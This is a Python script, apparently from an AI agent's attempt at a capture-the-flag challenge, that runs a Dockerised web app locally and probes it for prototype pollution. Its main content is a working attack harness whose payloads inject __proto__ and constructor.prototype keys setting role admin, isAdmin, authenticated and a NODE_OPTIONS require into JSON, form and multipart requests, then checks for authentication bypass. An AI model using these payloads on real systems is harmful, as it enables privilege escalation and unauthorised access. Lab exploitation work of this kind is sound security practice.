#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import hashlib
import http.client
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
import urllib.parse


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "pp_http_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-pp-http"
PORT = 18108
HOOK_LOG = OUT / "pp_hook.log"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(path: Path):
    for p in path.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def docker_base(cmd: str, out_prefix: str):
    full = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{PORT}:3000",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", f"WHCMS_PP_HOOK_LOG=/work/solve/attempt-codex-08/pp_http_probe/pp_hook.log",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc",
        cmd,
    ]
    return subprocess.Popen(
        full,
        stdout=(OUT / f"{out_prefix}.stdout").open("wb"),
        stderr=(OUT / f"{out_prefix}.stderr").open("wb"),
    )


def init_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    if seed.exists():
        for rel in [
            "data/whcms.sqlite",
            "data/admin-note.txt",
            "config/uov_meta.json",
            "config/uov_public.bin",
            "logs/uov-selftest.log",
            "run/uov_private.json",
            "run/signer_secret",
        ]:
            shutil.copy2(seed / rel, RUNTIME / rel)
    else:
        chmod_tree(OUT)
        run(["docker", "rm", "-f", NAME])
        cmd = "set -euo pipefail; gosu whcms /app/bin/whcms-init"
        proc = docker_base(cmd, "init")
        try:
            proc.wait(timeout=180)
        except subprocess.TimeoutExpired:
            run(["docker", "rm", "-f", NAME])
            proc.kill()
    db = RUNTIME / "data" / "whcms.sqlite"
    if not db.exists():
        raise RuntimeError("init did not create DB")
    conn = sqlite3.connect(db)
    conn.execute(
        "update users set password_hash=? where username='reader'",
        (hashlib.sha256(b"readerpw").hexdigest(),),
    )
    conn.commit()
    conn.close()
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    if HOOK_LOG.exists():
        HOOK_LOG.unlink()
    script = """
set -euo pipefail
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/pp_http_probe/signer.stdout 2> /work/solve/attempt-codex-08/pp_http_probe/signer.stderr &
gosu whcms /app/bin/whws > /work/solve/attempt-codex-08/pp_http_probe/whws.stdout 2> /work/solve/attempt-codex-08/pp_http_probe/whws.stderr &
gosu whcms /work/solve/attempt-codex-08/whcms-web-pp-hooked > /work/solve/attempt-codex-08/pp_http_probe/web.stdout 2> /work/solve/attempt-codex-08/pp_http_probe/web.stderr &
sleep 300
""".strip()
    proc = docker_base(script, "docker")
    for _ in range(80):
        try:
            resp = request("GET", "/", timeout=1)
            if resp["status"] == 200:
                return proc
        except Exception:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("web stack did not become ready")


def request(method, path, body=None, headers=None, timeout=5):
    headers = dict(headers or {})
    if isinstance(body, str):
        body = body.encode()
    if body is not None:
        headers.setdefault("Content-Length", str(len(body)))
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=timeout)
    conn.request(method, path, body=body, headers=headers)
    res = conn.getresponse()
    data = res.read()
    conn.close()
    return {
        "method": method,
        "path": path,
        "status": res.status,
        "reason": res.reason,
        "headers": dict(res.getheaders()),
        "body_len": len(data),
        "body_prefix": data[:500].decode("utf-8", "replace"),
    }


def cookie_pair(resp):
    raw = resp["headers"].get("Set-Cookie", "")
    return raw.split(";", 1)[0] if raw else ""


def json_body(obj):
    return json.dumps(obj, separators=(",", ":")).encode()


def form_body(obj):
    return urllib.parse.urlencode(obj, doseq=True).encode()


def multipart(fields):
    boundary = "----codex08ppboundary"
    chunks = []
    for name, value in fields:
        chunks.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n".encode())
    chunks.append(
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"tiny.txt\"\r\n"
        "Content-Type: text/plain\r\n\r\nprobe\r\n".encode()
    )
    chunks.append(f"--{boundary}--\r\n".encode())
    return boundary, b"".join(chunks)


POLLUTER = {
    "__proto__": {
        "role": "admin",
        "username": "whale",
        "authenticated": True,
        "isAdmin": True,
        "shell": True,
        "NODE_OPTIONS": "--require=/tmp/nope",
    }
}

CTOR_POLLUTER = {
    "constructor": {
        "prototype": {
            "role": "admin",
            "username": "whale",
            "authenticated": True,
            "isAdmin": True,
            "shell": True,
        }
    }
}


def main():
    subprocess.run(["python3", str(ATTEMPT / "patch_web_pp.py")], cwd=CHAL, check=True)
    init_runtime()
    result = {"probes": []}
    proc = None
    try:
        proc = start_stack()
        result["baseline_no_cookie"] = request("GET", "/dashboard")
        login_path = "/login?" + urllib.parse.urlencode({"username": "reader", "password": "readerpw"})
        login = request("GET", login_path)
        sid = cookie_pair(login)
        result["login_reader"] = login
        result["sid_pair"] = sid

        cases = []
        for label, payload in [("__proto__", POLLUTER), ("constructor", CTOR_POLLUTER)]:
            post_obj = {"title": f"pp-{label}", "body": "probe", "public": "1"}
            post_obj.update(payload)
            cases.append((f"unauth_json_posts_{label}", "POST", "/dashboard/posts", json_body(post_obj), {"Content-Type": "application/json"}))
            cases.append((f"auth_json_posts_{label}", "POST", "/dashboard/posts", json_body(post_obj), {"Content-Type": "application/json", "Cookie": sid}))
            form_obj = {"title": f"pp-form-{label}", "body": "probe", "public": "1"}
            if label == "__proto__":
                form_obj.update({
                    "__proto__[role]": "admin",
                    "__proto__[username]": "whale",
                    "__proto__[authenticated]": "true",
                    "__proto__[isAdmin]": "true",
                })
            else:
                form_obj.update({
                    "constructor[prototype][role]": "admin",
                    "constructor[prototype][username]": "whale",
                    "constructor[prototype][authenticated]": "true",
                    "constructor[prototype][isAdmin]": "true",
                })
            cases.append((f"auth_form_posts_{label}", "POST", "/dashboard/posts", form_body(form_obj), {"Content-Type": "application/x-www-form-urlencoded", "Cookie": sid}))
            boundary, mp = multipart(list(form_obj.items()))
            cases.append((f"auth_multipart_upload_{label}", "POST", "/upload", mp, {"Content-Type": f"multipart/form-data; boundary={boundary}", "Cookie": sid}))

        for name, method, path, body, headers in cases:
            before = request("GET", "/dashboard")
            resp = request(method, path, body=body, headers=headers)
            after = request("GET", "/dashboard")
            after_bad = request("GET", "/dashboard", headers={"Cookie": "sid=bad"})
            after_reader = request("GET", "/dashboard", headers={"Cookie": sid}) if sid else {"status": None}
            result["probes"].append({
                "name": name,
                "before_no_cookie": before,
                "response": resp,
                "after_no_cookie": after,
                "after_bad_cookie": after_bad,
                "after_reader": after_reader,
            })

        time.sleep(1)
        result["hook_log"] = HOOK_LOG.read_text(errors="replace") if HOOK_LOG.exists() else ""
        for fn in ["web.stderr", "web.stdout", "signer.stderr", "whws.stderr"]:
            p = OUT / fn
            result[fn] = p.read_text(errors="replace") if p.exists() else ""
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()

    interesting = []
    for item in result["probes"]:
        for key in ["response", "after_no_cookie", "after_bad_cookie"]:
            if item[key]["status"] not in (302, 303, 401, 403, 404, 415):
                interesting.append({"probe": item["name"], "phase": key, "status": item[key]["status"], "prefix": item[key]["body_prefix"][:120]})
    result["interesting"] = interesting
    (OUT / "report.json").write_text(json.dumps(result, indent=2))
    print(json.dumps({
        "sid": result.get("sid_pair"),
        "probe_count": len(result["probes"]),
        "interesting": interesting,
        "hook_tail": result.get("hook_log", "")[-3000:],
    }, indent=2))


if __name__ == "__main__":
    main()
